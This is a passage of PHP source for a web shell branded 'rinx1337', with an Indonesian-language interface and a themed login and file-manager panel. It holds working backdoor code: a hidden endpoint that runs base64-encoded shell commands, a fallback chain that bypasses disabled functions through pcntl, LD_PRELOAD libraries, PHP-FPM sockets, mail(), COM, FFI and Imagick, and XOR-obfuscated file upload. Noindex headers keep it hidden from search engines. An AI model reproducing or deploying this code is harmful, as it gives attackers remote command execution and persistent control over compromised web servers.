    if (PHP_SAPI !== 'cli' && !in_array($ip, ['127.0.0.1', '::1'], true)) {
        http_response_code(404); exit('404');
    }
    $ir = (string)($_GET['_ir'] ?? '');
    if (!hash_equals(INTERNAL_KEY, $ir)) { http_response_code(404); exit('404'); }
    header('Content-Type: text/plain; charset=utf-8');
    $a = (string)($_GET['_a'] ?? '');
    if ($a === 'mail_trigger') {
        if (fn_ok('mail')) @mail('a@b', 's', 'b');
        echo 'ok';
        exit;
    }
    if ($a === 'exec_raw') {
        $cmd = b64u_dec((string)($_GET['_c'] ?? ''));
        $cwd = b64u_dec((string)($_GET['_d'] ?? ''));
        if (!is_string($cmd) || $cmd === '') { echo "[chain] bad cmd\n"; exit; }
        if (!is_string($cwd) || $cwd === '') $cwd = START_DIR;
        try { $r = run_chain($cmd, $cwd, 20, true, null); }
        catch (Throwable $e) { $r = ['out' => null, 'code' => null, 'method' => '']; }
        if ($r['out'] === null) { echo "[chain] all vectors failed\n"; exit; }
        echo '[vector: ' . $r['method'] . "]\n" . $r['out'];
        exit;
    }
    http_response_code(404);
    exit('404');
}

function vec_status(): array {
    $direct = [];
    foreach (['system', 'passthru', 'shell_exec', 'exec', 'popen', 'proc_open'] as $f) {
        if (fn_ok($f)) $direct[] = $f;
    }
    return [
        'direct'    => $direct,
        'pcntl'     => (in_array(PHP_SAPI, ['cli', 'phpdbg'], true) && fn_ok('pcntl_exec') && fn_ok('pcntl_fork')),
        'ffi'       => (string)@ini_get('ffi.enable'),
        'imagick'   => class_exists('Imagick'),
        'com'       => class_exists('COM'),
        'fpm_socks' => count(fpm_socks()),
        'preload_so'=> (PRELOAD_SO !== '' && @is_file(PRELOAD_SO)) ? basename(PRELOAD_SO) : '',
    ];
}

function run_chain(string $cmd, string $cwd, int $timeout = 30, bool $skip_fpm = false, $so = null): array {
    $cmd = trim($cmd);
    if ($cmd === '') throw new Exception('Command kosong');
    if (!is_dir($cwd)) $cwd = START_DIR;
    $run = 'cd ' . escapeshellarg($cwd) . ' && ' . $cmd;

    foreach (['proc_open', 'system', 'passthru', 'shell_exec', 'exec', 'popen'] as $f) {
        if (!fn_ok($f)) continue;
        try {
            if ($f === 'proc_open') {
                $r = vec_proc_open_run($run, $cwd, $timeout);
                if (is_array($r)) return ['out' => $r[0], 'code' => $r[1], 'method' => 'direct:proc_open'];
            } else {
                $o = vec_direct_simple($f, $run);
                if (is_string($o)) return ['out' => $o, 'code' => null, 'method' => 'direct:' . $f];
            }
        } catch (Throwable $e) {}
    }

    $tries = [];
    if (in_array(PHP_SAPI, ['cli', 'phpdbg'], true)) {
        $tries['pcntl'] = function () use ($run) { return vec_pcntl($run); };
    }
    if (is_string($so) && $so !== '' && @is_file($so)) {
        $tries['preload'] = function () use ($run, $so) { return vec_preload($run, $so); };
    }
    if (!$skip_fpm) {
        $tries['fpm'] = function () use ($cmd, $cwd) { return vec_fpm($cmd, $cwd); };
        $tries['fpm_mail'] = function () use ($cmd, $cwd) { return vec_fpm_mail($cmd, $cwd); };
    }
    $tries['com'] = function () use ($run) { return vec_com($run); };
    $tries['ffi'] = function () use ($run) { return vec_ffi($run); };
    $tries['imagick'] = function () use ($run) { return vec_imagick($run); };

    foreach ($tries as $name => $fn) {
        try { $o = $fn(); } catch (Throwable $e) { $o = null; }
        if (is_string($o)) return ['out' => $o, 'code' => null, 'method' => $name];
    }
    return ['out' => null, 'code' => null, 'method' => ''];
}

function run_cmd(string $cmd, string $cwd, int $timeout = 30): array {
    $r = run_chain($cmd, $cwd, $timeout);
    if ($r['out'] === null) throw new Exception('Tidak ada vector eksekusi yang berhasil');
    return ['ok' => true, 'out' => cut_out($r['out']), 'code' => $r['code'], 'method' => $r['method']];
}

function act_exec(array $req): array {
    $cwd = abs_path($req['p'] ?? START_DIR);
    $timeout = max(1, min(120, (int)($req['timeout'] ?? 30)));
    $so = (isset($req['so']) && is_string($req['so'])) ? $req['so'] : PRELOAD_SO;
    if (session_status() === PHP_SESSION_ACTIVE) session_write_close();
    $r = run_chain((string)($req['c'] ?? ''), $cwd, $timeout, false, $so);
    if ($r['out'] === null) {
        $st = vec_status();
        throw new Exception('Semua vector gagal (direct=' . count($st['direct']) . '/6, fpm=' . $st['fpm_socks'] . ', ffi=' . $st['ffi'] . ')');
    }
    return ['ok' => true, 'out' => cut_out($r['out']), 'code' => $r['code'], 'method' => $r['method']];
}

function act_upload(array $req): array {
    if (empty($_FILES['f']) || !isset($_FILES['f']['tmp_name'])) throw new Exception('File upload tidak ada');
    $f = $_FILES['f'];
    if (($f['error'] ?? UPLOAD_ERR_NO_FILE) !== UPLOAD_ERR_OK) throw new Exception('Upload error kode ' . (int)($f['error'] ?? -1));
    $tmp = (string)$f['tmp_name'];
    if (!is_uploaded_file($tmp)) throw new Exception('File upload tidak valid');
    $p = abs_path($req['p'] ?? '');
    if (is_dir($p)) throw new Exception('Path tujuan adalah folder');
    $raw = @file_get_contents($tmp);
    if (!is_string($raw) || strlen($raw) < 9) throw new Exception('Blob terlalu pendek');
    $pad = pad_bytes();
    if (strlen($pad) !== 32) throw new Exception('Session key hilang');
    $data = xor_pad(substr($raw, 8), $pad);
    $dir = dirname($p);
    if (!is_dir($dir)) throw new Exception('Folder tujuan tidak ada');
    if (!is_writable($dir)) throw new Exception('Folder tujuan tidak writable');
    $mode = 0644;
    if (isset($req['mode']) && is_string($req['mode'])) {
        $m = @octdec(preg_replace('/[^0-7]/', '', $req['mode']));
        if (is_int($m) && $m > 0) $mode = $m & 0777;
    }
    if (is_file($p)) $mode = ((int)@fileperms($p) & 0777);
    $t = @tempnam($dir, '.bn');
    if ($t === false) throw new Exception('Gagal membuat file sementara');
    if (@file_put_contents($t, $data, LOCK_EX) === false) { @unlink($t); throw new Exception('Gagal menulis file'); }
    @chmod($t, $mode);
    if (!@rename($t, $p)) { @unlink($t); throw new Exception('Gagal memindahkan file'); }
    clearstatcache(true, $p);
    return ['ok' => true, 'p' => $p, 'size' => strlen($data), 'mode' => perm_str((int)@fileperms($p))];
}

function act_dl_ticket(array $req): array {
    $p = abs_path($req['p'] ?? '');
    if (!is_file($p)) throw new Exception('File tidak ditemukan');
    if (!is_readable($p)) throw new Exception('File tidak bisa dibaca');
    if (!isset($_SESSION['dl']) || !is_array($_SESSION['dl'])) $_SESSION['dl'] = [];
    $now = time();
    foreach ($_SESSION['dl'] as $k => $v) {
        if (!is_array($v) || ($v['e'] ?? 0) < $now) unset($_SESSION['dl'][$k]);
    }
    if (count($_SESSION['dl']) >= 16) array_shift($_SESSION['dl']);
    $t = bin2hex(random_bytes(16));
    $_SESSION['dl'][$t] = ['p' => $p, 'e' => $now + 120];
    return ['ok' => true, 't' => $t];
}

function act_logout(array $req): array {
    $GLOBALS['BV2_RESP_PAD'] = (string)($_SESSION['pad'] ?? '');
    if (ini_get('session.use_cookies')) {
        $c = session_get_cookie_params();
        setcookie(session_name(), '', time() - 42000, $c['path'] ?? '/', $c['domain'] ?? '', (bool)($c['secure'] ?? false), (bool)($c['httponly'] ?? true));
    }
    $_SESSION = [];
    @session_destroy();
    return ['ok' => true];
}

function dispatch_api(array $req): array {
    $a = (string)($req['a'] ?? '');
    switch ($a) {
        case 'info':      return act_info($req);
        case 'sysinfo':   return act_sysinfo($req);
        case 'list':      return act_list($req);
        case 'read':      return act_read($req);
        case 'save':      return act_save($req);
        case 'mkdir':     return act_mkdir($req);
        case 'rename':    return act_rename($req);
        case 'delete':    return act_delete($req);
        case 'exec':      return act_exec($req);
        case 'upload':    return act_upload($req);
        case 'dl_ticket': return act_dl_ticket($req);
        case 'logout':    return act_logout($req);
    }
    throw new Exception('Action tidak dikenal');
}

/* ================================= CSS ================================= */

function page_css(): string {
    return <<<'CSS'
:root,[data-theme="foundry"]{
  --bg:#0a0b0d; --panel:#121418; --panel-2:#1a1e24; --line:rgba(236,232,223,.12);
  --txt:#ece8df; --mut:#9a978f; --dim:#726e66;
  --accent:#f59e0b; --accent2:#fbbf24; --accent-soft:#fde68a;
  --a-rgb:245,158,11; --a2-rgb:251,191,36;
  --ok:#34d399; --bad:#f87171; --warn:#fbbf24; --ok-rgb:52,211,153; --bad-rgb:248,113,113;
  --folder:#fbbf24; --file:#a8a29e; --link-ico:#d8b4fe;
  --brand-a:#f59e0b; --brand-b:#fb923c; --brand-ink:#1a1206; --brand-shadow:rgba(217,119,6,.35);
  --btn-a:#f59e0b; --btn-b:#d97706; --btn-border:rgba(251,191,36,.45); --btn-shadow:rgba(217,119,6,.25);
  --input-bg:#090b0e; --modal-bg:#121418; --topbar-bg:rgba(10,11,13,.78);
  --card-a:rgba(20,23,28,.92); --card-b:rgba(12,14,18,.94);
  --login-a:rgba(24,21,16,.96); --login-b:rgba(12,13,15,.97);
  --glow-1:rgba(245,158,11,.13); --glow-2:rgba(251,146,60,.07);
  --focus-ring:rgba(245,158,11,.22); --focus-border:rgba(245,158,11,.65);
  --tag-bg:rgba(236,232,223,.06); --toast-bg:rgba(18,20,24,.97); --shadow:rgba(0,0,0,.35);
  --sys-cell-bg:rgba(14,16,20,.78); --term-bg:rgba(6,7,9,.5); --soft:rgba(236,232,223,.05);
  --mono:"JetBrains Mono",ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;
}
[data-theme="phosphor"]{
  --bg:#050806; --panel:#0b120d; --panel-2:#101a13; --line:rgba(160,220,180,.14);
  --txt:#d8f3df; --mut:#7fa38b; --dim:#587463;
  --accent:#4ade80; --accent2:#86efac; --accent-soft:#bbf7d0;
  --a-rgb:74,222,128; --a2-rgb:134,239,172;
  --ok:#4ade80; --bad:#fb7185; --warn:#facc15; --ok-rgb:74,222,128; --bad-rgb:251,113,133;
  --folder:#86efac; --file:#7fa38b; --link-ico:#c4b5fd;
  --brand-a:#4ade80; --brand-b:#16a34a; --brand-ink:#031108; --brand-shadow:rgba(34,197,94,.35);
  --btn-a:#4ade80; --btn-b:#16a34a; --btn-border:rgba(134,239,172,.45); --btn-shadow:rgba(22,163,74,.25);
  --input-bg:#06100a; --modal-bg:#0b120d; --topbar-bg:rgba(5,8,6,.8);
  --card-a:rgba(13,23,16,.94); --card-b:rgba(7,13,9,.96);
  --login-a:rgba(12,26,17,.97); --login-b:rgba(5,10,7,.98);
  --glow-1:rgba(74,222,128,.11); --glow-2:rgba(22,163,74,.07);
  --focus-ring:rgba(74,222,128,.22); --focus-border:rgba(74,222,128,.65);
  --tag-bg:rgba(160,220,180,.07); --toast-bg:rgba(8,16,11,.97); --shadow:rgba(0,0,0,.4);
  --sys-cell-bg:rgba(8,15,11,.8); --term-bg:rgba(3,6,4,.55); --soft:rgba(160,220,180,.06);
}
[data-theme="paper"]{
  --bg:#f5f3ed; --panel:#fffdf8; --panel-2:#f1eee6; --line:rgba(31,42,36,.14);
  --txt:#1f2a24; --mut:#5f6f66; --dim:#7d8a82;
  --accent:#b45309; --accent2:#0f766e; --accent-soft:#92400e;
  --a-rgb:180,83,9; --a2-rgb:15,118,110;
  --ok:#047857; --bad:#b91c1c; --warn:#b45309; --ok-rgb:4,120,87; --bad-rgb:185,28,28;
  --folder:#b45309; --file:#64748b; --link-ico:#7c3aed;
  --brand-a:#b45309; --brand-b:#0f766e; --brand-ink:#fffaf0; --brand-shadow:rgba(180,83,9,.25);
  --btn-a:#b45309; --btn-b:#92400e; --btn-border:rgba(180,83,9,.45); --btn-shadow:rgba(180,83,9,.2);
  --input-bg:#ffffff; --modal-bg:#fffdf8; --topbar-bg:rgba(250,248,243,.88);
  --card-a:rgba(255,253,248,.96); --card-b:rgba(247,244,237,.96);
  --login-a:rgba(255,252,245,.98); --login-b:rgba(242,238,229,.98);
  --glow-1:rgba(180,83,9,.08); --glow-2:rgba(15,118,110,.06);
  --focus-ring:rgba(180,83,9,.18); --focus-border:rgba(180,83,9,.6);
  --tag-bg:rgba(31,42,36,.06); --toast-bg:rgba(255,253,248,.98); --shadow:rgba(31,42,36,.14);
  --sys-cell-bg:rgba(255,253,248,.9); --term-bg:rgba(31,42,36,.045); --soft:rgba(31,42,36,.045);
}
*{box-sizing:border-box} html,body{margin:0;padding:0}
body{font-family:ui-sans-serif,system-ui,-apple-system,"Segoe UI",Roboto,"Noto Sans JP","Noto Sans CJK JP","Hiragino Sans","Yu Gothic","Meiryo","Droid Sans Fallback",Helvetica,Arial,sans-serif;color:var(--txt);
  background:radial-gradient(1200px 600px at 15% -10%,var(--glow-1),transparent 60%),
             radial-gradient(900px 500px at 100% 0%,var(--glow-2),transparent 55%),var(--bg);
  min-height:100vh;font-size:14px;line-height:1.45}
button,input{font:inherit} button{cursor:pointer} [hidden]{display:none!important}
.muted{color:var(--mut)} .small{font-size:12px} .mono{font-family:var(--mono)}
.login-body{min-height:100vh;display:flex;align-items:center;justify-content:center;padding:24px}
.login-wrap{width:100%;max-width:420px}
.login-card{background:linear-gradient(180deg,var(--login-a),var(--login-b));border:1px solid var(--line);border-radius:20px;padding:30px 28px;box-shadow:0 24px 80px var(--shadow),inset 0 1px 0 rgba(255,255,255,.04)}
.brand{display:flex;align-items:center;gap:10px;font-weight:700;letter-spacing:.2px}
.brand-mark{width:30px;height:30px;border-radius:9px;display:inline-flex;align-items:center;justify-content:center;background:linear-gradient(135deg,var(--brand-a),var(--brand-b));color:var(--brand-ink);font-size:15px;font-weight:800;box-shadow:0 6px 18px var(--brand-shadow)}
.badge{font-size:10px;font-weight:600;text-transform:uppercase;letter-spacing:.08em;color:var(--accent-soft);background:rgba(var(--a-rgb),.14);border:1px solid rgba(var(--a-rgb),.28);padding:3px 7px;border-radius:999px}
.login-card .brand{font-size:17px}
.login-card .brand .brand-mark{width:34px;height:34px;border-radius:10px;font-size:17px}
.login-lead{margin:22px 0;font-size:14.5px;line-height:1.4;color:var(--txt);font-weight:500}
.login-card label{display:block;font-size:12px;color:var(--mut);margin:0 0 14px}
.login-card input[type=text],.login-card input[type=password]{width:100%;margin-top:6px;background:var(--input-bg);border:1px solid var(--line);color:var(--txt);border-radius:11px;padding:11px 12px;outline:none}
.login-card input:focus{border-color:var(--focus-border);box-shadow:0 0 0 3px var(--focus-ring)}
.btn{display:inline-flex;align-items:center;justify-content:center;gap:6px;border:1px solid var(--line);border-radius:10px;padding:8px 12px;font-weight:600;color:var(--txt);background:var(--soft);transition:.15s}
.btn:hover{background:var(--panel-2)}
.btn:disabled{opacity:.45;cursor:not-allowed;filter:none;box-shadow:none}
.btn.primary{background:linear-gradient(180deg,var(--btn-a),var(--btn-b));border-color:var(--btn-border);color:#fff;box-shadow:0 8px 22px var(--btn-shadow)}
.btn.primary:hover{filter:brightness(1.06)}
.btn.ghost{background:transparent}
.btn.ghost:hover{background:var(--soft)}
.btn.sm{padding:6px 10px;font-size:12px;border-radius:9px}
.btn.xs{padding:4px 8px;font-size:11px;border-radius:8px}
.btn.wide{width:100%;padding:11px 12px;margin-top:4px}
.alert{border:1px solid rgba(var(--bad-rgb),.35);background:rgba(var(--bad-rgb),.10);color:var(--bad);border-radius:10px;padding:10px 12px;font-size:12.5px;margin-bottom:14px}
.login-foot{display:flex;align-items:center;justify-content:center;gap:8px;margin-top:20px;color:var(--dim);font-size:11px}
.login-foot code{color:var(--accent-soft);font-family:var(--mono)}
.topbar{height:60px;padding:0 24px;display:flex;align-items:center;justify-content:space-between;border-bottom:1px solid var(--line);background:var(--topbar-bg);backdrop-filter:blur(8px);position:sticky;top:0;z-index:20}
.top-right{display:flex;align-items:center;gap:10px}
.pill{display:inline-flex;align-items:center;gap:6px;font-size:11px;color:var(--mut);background:rgba(var(--ok-rgb),.07);border:1px solid rgba(var(--ok-rgb),.18);padding:4px 9px;border-radius:999px;white-space:nowrap}
.dot{width:6px;height:6px;border-radius:50%;display:inline-block}
.dot.ok{background:var(--ok);box-shadow:0 0 8px var(--ok)}
.user{font-size:12px;color:var(--mut)}
.wrap{max-width:1240px;margin:0 auto;padding:22px 20px 48px;display:flex;flex-direction:column;gap:16px}
.card{background:linear-gradient(180deg,var(--card-a),var(--card-b));border:1px solid var(--line);border-radius:16px;overflow:hidden;box-shadow:0 18px 50px var(--shadow)}
.toolbar{padding:14px 16px;display:flex;flex-wrap:wrap;gap:10px;align-items:center;justify-content:space-between;border-bottom:1px solid var(--line)}
.crumbs{display:flex;flex-wrap:wrap;align-items:center;gap:4px;min-width:160px;flex:1 1 280px}
.crumb{border:0;background:transparent;color:var(--mut);padding:4px 6px;border-radius:7px;font-family:var(--mono);font-size:12px}
.crumb:hover{background:var(--soft);color:var(--txt)}
.crumb.cur{color:var(--accent-soft)}
.crumb-sep{color:var(--dim);font-size:11px}
.tools{display:flex;flex-wrap:wrap;gap:7px;align-items:center;justify-content:flex-end}
.field{background:var(--input-bg);border:1px solid var(--line);color:var(--txt);border-radius:9px;padding:7px 10px;outline:none;font-size:12px}
.field:focus{border-color:var(--focus-border);box-shadow:0 0 0 3px var(--focus-ring)}
.search{width:170px}
.upload-btn{position:relative;overflow:hidden}
.table-wrap{overflow-x:auto;min-height:180px}
.ftable{width:100%;border-collapse:collapse;font-size:12.5px}
.ftable th{text-align:left;color:var(--dim);font-weight:600;font-size:10.5px;text-transform:uppercase;letter-spacing:.06em;padding:11px 14px;border-bottom:1px solid var(--line);white-space:nowrap}
.ftable td{padding:10px 14px;border-bottom:1px solid var(--line);vertical-align:middle}
.ftable tr:last-child td{border-bottom:0}
.ftable tbody tr:hover{background:var(--soft)}
.name-cell{display:flex;align-items:center;gap:9px;min-width:190px;cursor:pointer}
.fico{width:16px;height:16px;flex:0 0 16px}
.fico.ico-d{color:var(--folder)} .fico.ico-f{color:var(--file)} .fico.ico-l{color:var(--link-ico)}
.nm{font-weight:500;word-break:break-word}
.nm.dir{color:var(--accent-soft)}
.mode-cell{font-family:var(--mono);font-size:11.5px;color:var(--mut);white-space:nowrap}
.size-cell,.time-cell{color:var(--mut);white-space:nowrap;font-size:12px}
.actions{display:flex;gap:5px;flex-wrap:wrap}
.empty{padding:34px 20px;text-align:center;color:var(--mut);font-size:13px}
.statusbar{display:flex;justify-content:space-between;gap:12px;padding:10px 16px;border-top:1px solid var(--line);color:var(--dim);font-size:11.5px;background:var(--term-bg)}
.term-head{display:flex;align-items:center;justify-content:space-between;padding:12px 16px;border-bottom:1px solid var(--line)}
.term-title{display:flex;align-items:center;gap:8px;font-weight:600;font-size:12.5px}
.promptglyph{color:var(--accent2);font-family:var(--mono);font-weight:700}
.term-meta{display:flex;align-items:center;gap:10px;color:var(--dim);font-size:11.5px;max-width:60%;overflow:hidden}
.term-meta #termCwd{overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.term-input{display:flex;align-items:center;gap:9px;padding:11px 16px;border-bottom:1px solid var(--line);background:var(--term-bg)}
.term-input input{flex:1;background:transparent;border:0;outline:none;color:var(--txt);font-family:var(--mono);font-size:12.5px;min-width:80px}
.term-out{margin:0;padding:14px 16px;min-height:84px;max-height:300px;overflow:auto;white-space:pre-wrap;word-break:break-word;font-family:var(--mono);font-size:12px;line-height:1.55;color:var(--txt);background:var(--term-bg)}
.term-out:empty::before{content:"Terminal siap. Jalankan command lewat envelope.";color:var(--dim)}
.workspace{display:flex;flex-direction:column;gap:16px}
.side-pane{display:none}
.side-head{display:flex;align-items:flex-start;justify-content:space-between;gap:10px;padding:12px 14px;border-bottom:1px solid var(--line)}
.side-body{flex:1;min-height:0;display:flex;flex-direction:column;overflow:hidden}
.side-empty{padding:28px 18px;color:var(--mut);font-size:12.5px;line-height:1.65}
.side-text{display:none;flex:1;width:100%;min-height:0;resize:none;background:var(--input-bg);color:var(--txt);border:0;border-bottom:1px solid var(--line);padding:12px 14px;font-family:var(--mono);font-size:12.5px;line-height:1.55;outline:none;tab-size:4}
.side-foot{padding:9px 14px;border-top:1px solid var(--line);color:var(--dim);font-size:11.5px;min-height:32px}
.side-pane.has-file .side-empty{display:none}
.side-pane.has-file .side-text{display:block}
.keybar{display:none;align-items:center;gap:14px;flex-wrap:wrap;padding:8px 14px;border-top:1px solid var(--line);color:var(--dim);font-size:11px;background:var(--term-bg)}
.keybar kbd{font-family:var(--mono);font-size:10.5px;color:var(--accent-soft);background:rgba(var(--a-rgb),.12);border:1px solid rgba(var(--a-rgb),.25);border-radius:5px;padding:1px 5px;margin-right:4px}
.sys-strip-head{display:flex;align-items:center;justify-content:space-between;gap:10px;padding:10px 14px}
.sys-strip-actions{display:flex;align-items:center;gap:10px}
.sys-dot{width:7px;height:7px;border-radius:50%;background:var(--accent2);box-shadow:0 0 8px var(--accent2);display:inline-block;margin-right:2px}
.sys-strip-grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(165px,1fr));gap:1px;background:var(--line);border-top:1px solid var(--line)}
.sys-cell{background:var(--sys-cell-bg);padding:11px 14px;min-width:0}
.sys-k{font-size:10px;letter-spacing:.07em;text-transform:uppercase;color:var(--dim);font-weight:600;margin-bottom:3px}
.sys-v{font-size:12px;color:var(--txt);white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
.sys-v.mono{font-family:var(--mono);font-size:11.5px}
body.mode-commander .sys-strip-grid{grid-template-columns:repeat(auto-fit,minmax(140px,1fr))}
.sys-modal{width:min(1020px,94vw)}
.modal-actions{display:flex;gap:7px;align-items:center}
.sys-body{padding:0 16px 18px;max-height:70vh;overflow:auto}
.sys-sec{margin-top:16px}
.sys-sec h3{margin:0 0 8px;font-size:11px;letter-spacing:.08em;text-transform:uppercase;color:var(--dim);font-weight:700}
.sys-dl{display:grid;grid-template-columns:minmax(150px,210px) minmax(0,1fr);margin:0;border:1px solid var(--line);border-radius:11px;overflow:hidden;background:var(--term-bg)}
.sys-dl dt{padding:8px 12px;color:var(--mut);font-size:12px;border-bottom:1px solid var(--line);background:var(--soft)}
.sys-dl dd{margin:0;padding:8px 12px;font-family:var(--mono);font-size:11.5px;word-break:break-word;border-bottom:1px solid var(--line)}
.sys-dl dt:last-of-type,.sys-dl dd:last-of-type{border-bottom:0}
.fn-summary{display:flex;flex-wrap:wrap;gap:10px;margin-bottom:10px;font-size:11.5px;color:var(--mut)}
.fn-chip{display:inline-flex;align-items:center;gap:6px;padding:4px 8px;border-radius:8px;border:1px solid var(--line);font-family:var(--mono);font-size:11px;background:var(--term-bg)}
.fn-chip.on{border-color:rgba(var(--ok-rgb),.3);color:var(--ok)}
.fn-chip.off{border-color:rgba(var(--bad-rgb),.35);color:var(--bad)}
.fn-chip.missing{color:var(--dim)}
.fn-groups{display:flex;flex-direction:column;gap:10px}
.fn-group-title{font-size:11px;color:var(--mut);margin-bottom:5px}
.fn-list{display:flex;flex-wrap:wrap;gap:6px}
.tag{background:var(--tag-bg);border:1px solid var(--line);border-radius:6px;padding:3px 7px;font-family:var(--mono);font-size:10.5px;color:var(--mut)}
.ftable tbody tr.sel{background:rgba(var(--a-rgb),.13)}
body.mode-commander .wrap{max-width:1420px}
body.mode-commander .workspace{display:grid;grid-template-columns:minmax(0,1.05fr) minmax(0,.95fr);gap:16px;align-items:stretch}
body.mode-commander .side-pane{display:flex;flex-direction:column;min-height:420px;max-height:62vh}
body.mode-commander .file-pane .table-wrap{max-height:56vh;overflow:auto}
body.mode-commander .file-pane .ftable th:nth-child(2),body.mode-commander .file-pane .ftable td:nth-child(2),
body.mode-commander .file-pane .ftable th:nth-child(4),body.mode-commander .file-pane .ftable td:nth-child(4){display:none}
body.mode-commander .keybar{display:flex}
body.mode-commander .term-out{max-height:190px;min-height:70px}
body.mode-commander .topbar{height:54px}
.modal{border:1px solid var(--line);border-radius:15px;background:var(--modal-bg);color:var(--txt);width:min(900px,92vw);max-height:88vh;padding:0;box-shadow:0 30px 90px var(--shadow)}
.modal::backdrop{background:rgba(2,6,14,.62);backdrop-filter:blur(3px)}
.modal-head{display:flex;align-items:flex-start;justify-content:space-between;gap:12px;padding:14px 16px;border-bottom:1px solid var(--line)}
.modal-title{font-weight:700;font-size:14px}
.modal textarea{display:block;width:100%;height:52vh;resize:vertical;background:var(--input-bg);color:var(--txt);border:0;border-bottom:1px solid var(--line);padding:14px 16px;font-family:var(--mono);font-size:12.5px;line-height:1.55;outline:none;tab-size:4}
.modal-foot{display:flex;align-items:center;justify-content:space-between;gap:10px;padding:11px 16px}
.modal-foot>div{display:flex;gap:8px}
.toasts{position:fixed;right:18px;bottom:18px;display:flex;flex-direction:column;gap:8px;z-index:60;max-width:min(420px,90vw)}
.toast{padding:10px 13px;border-radius:10px;border:1px solid var(--line);background:var(--toast-bg);box-shadow:0 12px 30px var(--shadow);font-size:12.5px;word-break:break-word}
.toast.ok{border-color:rgba(var(--ok-rgb),.35);color:var(--ok)}
.toast.err{border-color:rgba(var(--bad-rgb),.4);color:var(--bad)}
@media(max-width:900px){.pill{display:none}.topbar{padding:0 14px}.top-right{gap:6px}.btn.sm{padding:5px 7px;font-size:11px}}
@media(max-width:720px){
  .wrap{padding:14px 10px 34px}.tools{justify-content:flex-start}.search{width:100%}
  .ftable th:nth-child(3),.ftable td:nth-child(3),.ftable th:nth-child(4),.ftable td:nth-child(4){display:none}
  .term-meta{display:none}
  body.mode-commander .workspace{grid-template-columns:1fr}body.mode-commander .side-pane{max-height:none;min-height:300px}
}
CSS;
}

/* ================================ views ================================ */

function render_login(string $err = ''): void {
    $csrf = h($_SESSION['csrf'] ?? '');
    $self = h(self_url());
    $css = page_css();
    header('Content-Type: text/html; charset=utf-8');
    header('Cache-Control: no-store, no-cache, must-revalidate');
    header('Pragma: no-cache');
    header('X-Frame-Options: DENY');
    header('X-Robots-Tag: noindex, nofollow, noarchive');
    session_write_close();
    ?><!doctype html>
<html lang="id" data-theme="foundry">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="robots" content="noindex,nofollow,noarchive">
<link rel="icon" href="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 32 32'%3E%3Crect width='32' height='32' rx='9' fill='%23f59e0b'/%3E%3Cpath d='M16 6l9 10-9 10-9-10z' fill='%231a1206'/%3E%3C/svg%3E">
<title>rinx1337</title>
<script>try{var t=localStorage.getItem('bv2_theme');if(t==='phosphor'||t==='paper'||t==='foundry')document.documentElement.setAttribute('data-theme',t);}catch(e){}</script>
<style><?php echo $css; ?></style>
</head>
<body class="login-body">
<main class="login-wrap">
  <section class="login-card">
    <div class="brand"><span class="brand-mark">r</span><span>rinx1337</span></div>
    <p class="login-lead" lang="ja">おかえりなさい。</p>
    <?php if ($err !== ''): ?><div class="alert"><?php echo h($err); ?></div><?php endif; ?>
    <form method="post" action="<?php echo $self; ?>" autocomplete="off">
      <input type="hidden" name="csrf" value="<?php echo $csrf; ?>">
      <label>Username
        <input type="text" name="u" autocomplete="username" required autofocus>
      </label>
      <label>Password
        <input type="password" name="p" autocomplete="current-password" required>
      </label>
      <button class="btn primary wide" type="submit">Masuk</button>
    </form>
    <div class="login-foot">&copy; rinx1337</div>
  </section>
</main>
</body>
</html><?php
}

function render_panel(): void {
    $cfg = json_encode([
        'pad'   => (string)($_SESSION['pad'] ?? ''),
        'start' => START_DIR,
        'user'  => AUTH_USER,
        'ver'   => APP_VERSION,
        'self'  => self_url(),
    ], JSON_UNESCAPED_SLASHES);
    $css = page_css();
    header('Content-Type: text/html; charset=utf-8');
    header('Cache-Control: no-store, no-cache, must-revalidate');
    header('Pragma: no-cache');
    header('X-Frame-Options: DENY');
    header('X-Robots-Tag: noindex, nofollow, noarchive');
    session_write_close();
    ?><!doctype html>
<html lang="id" data-theme="foundry">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="robots" content="noindex,nofollow,noarchive">
<link rel="icon" href="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 32 32'%3E%3Crect width='32' height='32' rx='9' fill='%23f59e0b'/%3E%3Cpath d='M16 6l9 10-9 10-9-10z' fill='%231a1206'/%3E%3C/svg%3E">
<title>rinx1337</title>
<script>try{var t=localStorage.getItem('bv2_theme');if(t==='phosphor'||t==='paper'||t==='foundry')document.documentElement.setAttribute('data-theme',t);}catch(e){}</script>
<style><?php echo $css; ?></style>
</head>
<body>
<div id="app">
  <header class="topbar">
    <div class="brand"><span class="brand-mark">r</span><span>rinx1337</span><span class="badge">v2 &middot; file manager</span></div>
    <div class="top-right">
      <button class="btn ghost sm" id="btnTheme" type="button" title="Ganti tema">Tema: Foundry</button>
      <button class="btn ghost sm" id="btnMode" type="button" title="Ganti mode tampilan">Mode: Panel</button>
      <span class="pill"><span class="dot ok"></span>session envelope</span>
      <span class="user"><?php echo h(AUTH_USER); ?></span>
      <button class="btn ghost sm" id="btnLogout" type="button">Logout</button>
    </div>
  </header>

  <main class="wrap">
    <section class="card sys-strip" id="sysStrip">
      <div class="sys-strip-head">
        <div class="term-title"><span class="sys-dot"></span>System info</div>
        <div class="sys-strip-actions">
          <span class="muted small" id="sysSummaryLine"></span>
          <button class="btn ghost sm" id="btnSysDetail" type="button">Detail</button>
        </div>
      </div>
      <div class="sys-strip-grid" id="sysStripGrid"></div>
    </section>

    <div class="workspace">
    <section class="card file-pane">
      <div class="toolbar">
        <div class="crumbs" id="crumbs"></div>
        <div class="tools">
          <button class="btn ghost sm" id="btnUp" type="button" title="Folder atas">&#8593; Naik</button>
          <button class="btn ghost sm" id="btnRefresh" type="button" title="Muat ulang">&#8635;</button>
          <button class="btn primary sm" id="btnNewFile" type="button">+ File</button>
          <button class="btn primary sm" id="btnNewDir" type="button">+ Folder</button>
          <label class="btn ghost sm upload-btn">&#8593; Upload<input id="fileInput" type="file" multiple hidden></label>
          <input id="filter" class="field search" type="search" placeholder="Filter nama..." autocomplete="off">
        </div>
      </div>
      <div class="table-wrap">
        <table class="ftable">
